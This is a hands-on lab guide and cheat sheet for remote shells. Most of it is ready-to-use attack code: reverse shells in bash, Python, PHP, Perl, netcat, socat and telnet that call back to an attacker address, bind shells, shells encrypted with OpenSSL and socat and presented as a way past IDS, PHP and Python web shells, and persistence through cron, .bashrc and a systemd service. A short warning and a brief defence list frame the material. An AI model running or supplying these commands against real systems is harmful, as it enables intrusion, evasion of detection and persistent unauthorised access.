# Reverse Shell & Bind Shell — Lab

## Overview

Shells are the foundation of remote access. Two types:

- **Bind shell**: Target opens a port and listens. You connect to it. Blocked by firewalls, inbound NAT.
- **Reverse shell**: Target initiates a connection back to you. Bypasses firewalls and NAT (outbound allowed).

**WARNING: Lab only on your own machines. Unauthorized shell access is a crime.**

---

## 1. Bind Shell — Target Listens, You Connect

### Netcat (with -e flag)

```bash
# On TARGET — listen and attach /bin/bash
nc -lvnp 4444 -e /bin/bash

# On ATTACKER — connect
nc 192.168.1.10 4444

# Type commands once connected:
whoami
id
uname -a
```

### Verify bind shell works

```bash
# From attacker:
echo "whoami; id" | nc -w 2 192.168.1.10 4444
```

### Python bind shell (when nc lacks -e)

```bash
# On TARGET
python3 -c '
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
s.bind(("0.0.0.0",4444))
s.listen(1)
conn,addr=s.accept()
os.dup2(conn.fileno(),0)
os.dup2(conn.fileno(),1)
os.dup2(conn.fileno(),2)
subprocess.call(["/bin/bash","-i"])
'
```

Connect with: `nc 192.168.1.10 4444`

---

## 2. Reverse Shell — Target Calls Back to You

### Setup on attacker (your machine)

```bash
# Listen for incoming connection
nc -lvnp 4444
```

### Bash reverse shell (target)

```bash
bash -i >& /dev/tcp/192.168.1.5/4444 0>&1
```

### Verify

```bash
# On your listener, you should see a bash prompt
# Type: whoami — should return the target's user
```

### Python reverse shell

```bash
# On target — one-liner
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.1.5",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'
```

Or save as a script:

```python
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("192.168.1.5",4444))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
subprocess.call(["/bin/bash","-i"])
```

### PHP reverse shell

```bash
php -r '$sock=fsockopen("192.168.1.5",4444);exec("/bin/bash -i <&3 >&3 2>&3");'
```

### Perl reverse shell

```bash
perl -e 'use Socket;$i="192.168.1.5";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");};'
```

### Netcat without -e (mkfifo trick)

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 192.168.1.5 4444 >/tmp/f
```

### Socat reverse shell

```bash
# On TARGET:
socat TCP:192.168.1.5:4444 EXEC:/bin/bash

# On ATTACKER (listen):
socat file:`tty`,raw,echo=0 TCP-LISTEN:4444
```

### Verify reverse shell works

```bash
# Terminal 1 (attacker): nc -lvnp 4444
# Terminal 2 (target): bash -i >& /dev/tcp/127.0.0.1/4444 0>&1

# If testing locally, use 127.0.0.1 on both ends
```

---

## 3. Encrypted Shells — Bypass IDS

### OpenSSL encrypted reverse shell

```bash
# Step 1 — On ATTACKER: generate cert and listen
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes -subj "/CN=localhost"
openssl s_server -quiet -key key.pem -cert cert.pem -port 4444

# Step 2 — On TARGET: connect back encrypted
mkfifo /tmp/s; /bin/bash -i < /tmp/s 2>&1 | openssl s_client -quiet -connect 192.168.1.5:4444 > /tmp/s; rm /tmp/s
```

### Socat encrypted (with SSL)

```bash
# On ATTACKER — listen with SSL
socat OPENSSL-LISTEN:4444,cert=cert.pem,verify=0,fork STDOUT

# On TARGET — connect with SSL, exec bash
socat OPENSSL:192.168.1.5:4444,verify=0 EXEC:/bin/bash
```

### Verify encryption

```bash
# Start the listener, connect from target
# On attacker, capture the traffic: sudo tcpdump -i any port 4444 -X -c 10
# Traffic should appear as encrypted gibberish
```

---

## 4. Upgrade to Fully Interactive TTY

Basic reverse shells lack tab completion, arrow keys, job control (Ctrl+C kills the connection).

### Upgrade with Python

```bash
# In your received shell:
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Press Ctrl+Z to background the shell
# On YOUR attacker terminal:
stty raw -echo; fg
# Press Enter twice, then:
export TERM=xterm

# Test: try tab completion, arrow keys, Ctrl+C
```

### Upgrade with script + stty

```bash
# In your received shell:
script /dev/null -c bash
# Press Ctrl+D, then return to your attacker terminal:
stty raw -echo; fg
```

### Socat fully interactive from the start

```bash
# On ATTACKER:
socat file:`tty`,raw,echo=0 TCP-LISTEN:4444

# On TARGET:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane TCP:192.168.1.5:4444
```

---

## 5. Web Shell (HTTP-based)

### PHP web shell

```bash
# Upload this to target's web root
echo '<?php system($_GET["cmd"]); ?>' | sudo tee /var/www/html/shell.php

# Use from browser or curl:
curl "http://192.168.1.10/shell.php?cmd=id"
curl "http://192.168.1.10/shell.php?cmd=ls%20-la"
curl "http://192.168.1.10/shell.php?cmd=cat%20/etc/passwd"
```

### Python web shell server

```bash
# On TARGET
python3 -c '
from http.server import BaseHTTPRequestHandler,HTTPServer
import subprocess,urllib.parse
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        q=urllib.parse.urlparse(self.path).query
        r=subprocess.run(urllib.parse.parse_qs(q).get("cmd",["id"])[0],shell=True,capture_output=True,text=True)
        self.send_response(200);self.end_headers()
        self.wfile.write((r.stdout+r.stderr).encode())
HTTPServer(("0.0.0.0",8080),H).serve_forever()
'

# On ATTACKER:
curl "http://192.168.1.10:8080/?cmd=id"
curl "http://192.168.1.10:8080/?cmd=uname -a"
```

---

## 6. Persistence — Survive Reboot

### Cron reverse shell (every 5 minutes)

```bash
# On target
(crontab -l 2>/dev/null; echo "*/5 * * * * bash -i >& /dev/tcp/192.168.1.5/4444 0>&1") | crontab -

# List to verify
crontab -l
```

### .bashrc reverse shell

```bash
echo 'bash -i >& /dev/tcp/192.168.1.5/4444 0>&1 &' >> ~/.bashrc
```

### systemd service

```bash
sudo tee /etc/systemd/system/rshell.service <<EOF
[Unit]
Description=Reverse Shell Service
[Service]
Type=simple
ExecStart=/bin/bash -c "while true; do bash -i >& /dev/tcp/192.168.1.5/4444 0>&1; sleep 30; done"
Restart=always
RestartSec=10
[Install]
WantedBy=multi-user.target
EOF

sudo systemctl daemon-reload
sudo systemctl enable --now rshell.service
```

---

## 7. One-Liner Reverse Shell Cheat Sheet

Replace `192.168.1.5` and `4444` with your IP/port.

| Language | One-liner |
|---|---|
| **Bash** | `bash -i >& /dev/tcp/192.168.1.5/4444 0>&1` |
| **Python** | `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("192.168.1.5",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'` |
| **PHP** | `php -r '$s=fsockopen("192.168.1.5",4444);exec("/bin/bash -i <&3 >&3 2>&3");'` |
| **Perl** | `perl -e 'use Socket;$i="192.168.1.5";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");'` |
| **Netcat (no -e)** | `rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f\|/bin/bash -i 2>&1\|nc 192.168.1.5 4444 >/tmp/f` |
| **Netcat (with -e)** | `nc -e /bin/bash 192.168.1.5 4444` |
| **Socat** | `socat TCP:192.168.1.5:4444 EXEC:/bin/bash` |
| **OpenSSL** | `mkfifo /tmp/s;/bin/bash -i < /tmp/s 2>&1\|openssl s_client -quiet -connect 192.168.1.5:4444 > /tmp/s;rm /tmp/s` |
| **Telnet** | `rm -f /tmp/p;mknod /tmp/p p&&telnet 192.168.1.5 4444 0</tmp/p\|/bin/bash 1>/tmp/p` |

---

## Defense Notes

- **Bind shells** are blocked by host firewalls and inbound NAT — rarely work on real targets
- **Reverse shells** bypass firewalls because outbound connections are usually allowed
- **Encrypted shells** (OpenSSL, Socat) bypass signature-based DPI/IDS
- **Application whitelisting** blocks bash/python/php execution for unapproved users
- **Egress filtering** — block outbound connections to unknown ports
- **Monitor for unusual** outbound connections, cron entries, and unexpected processes
- After the lab: check your own firewall (`sudo ufw status`) and see which ports are open
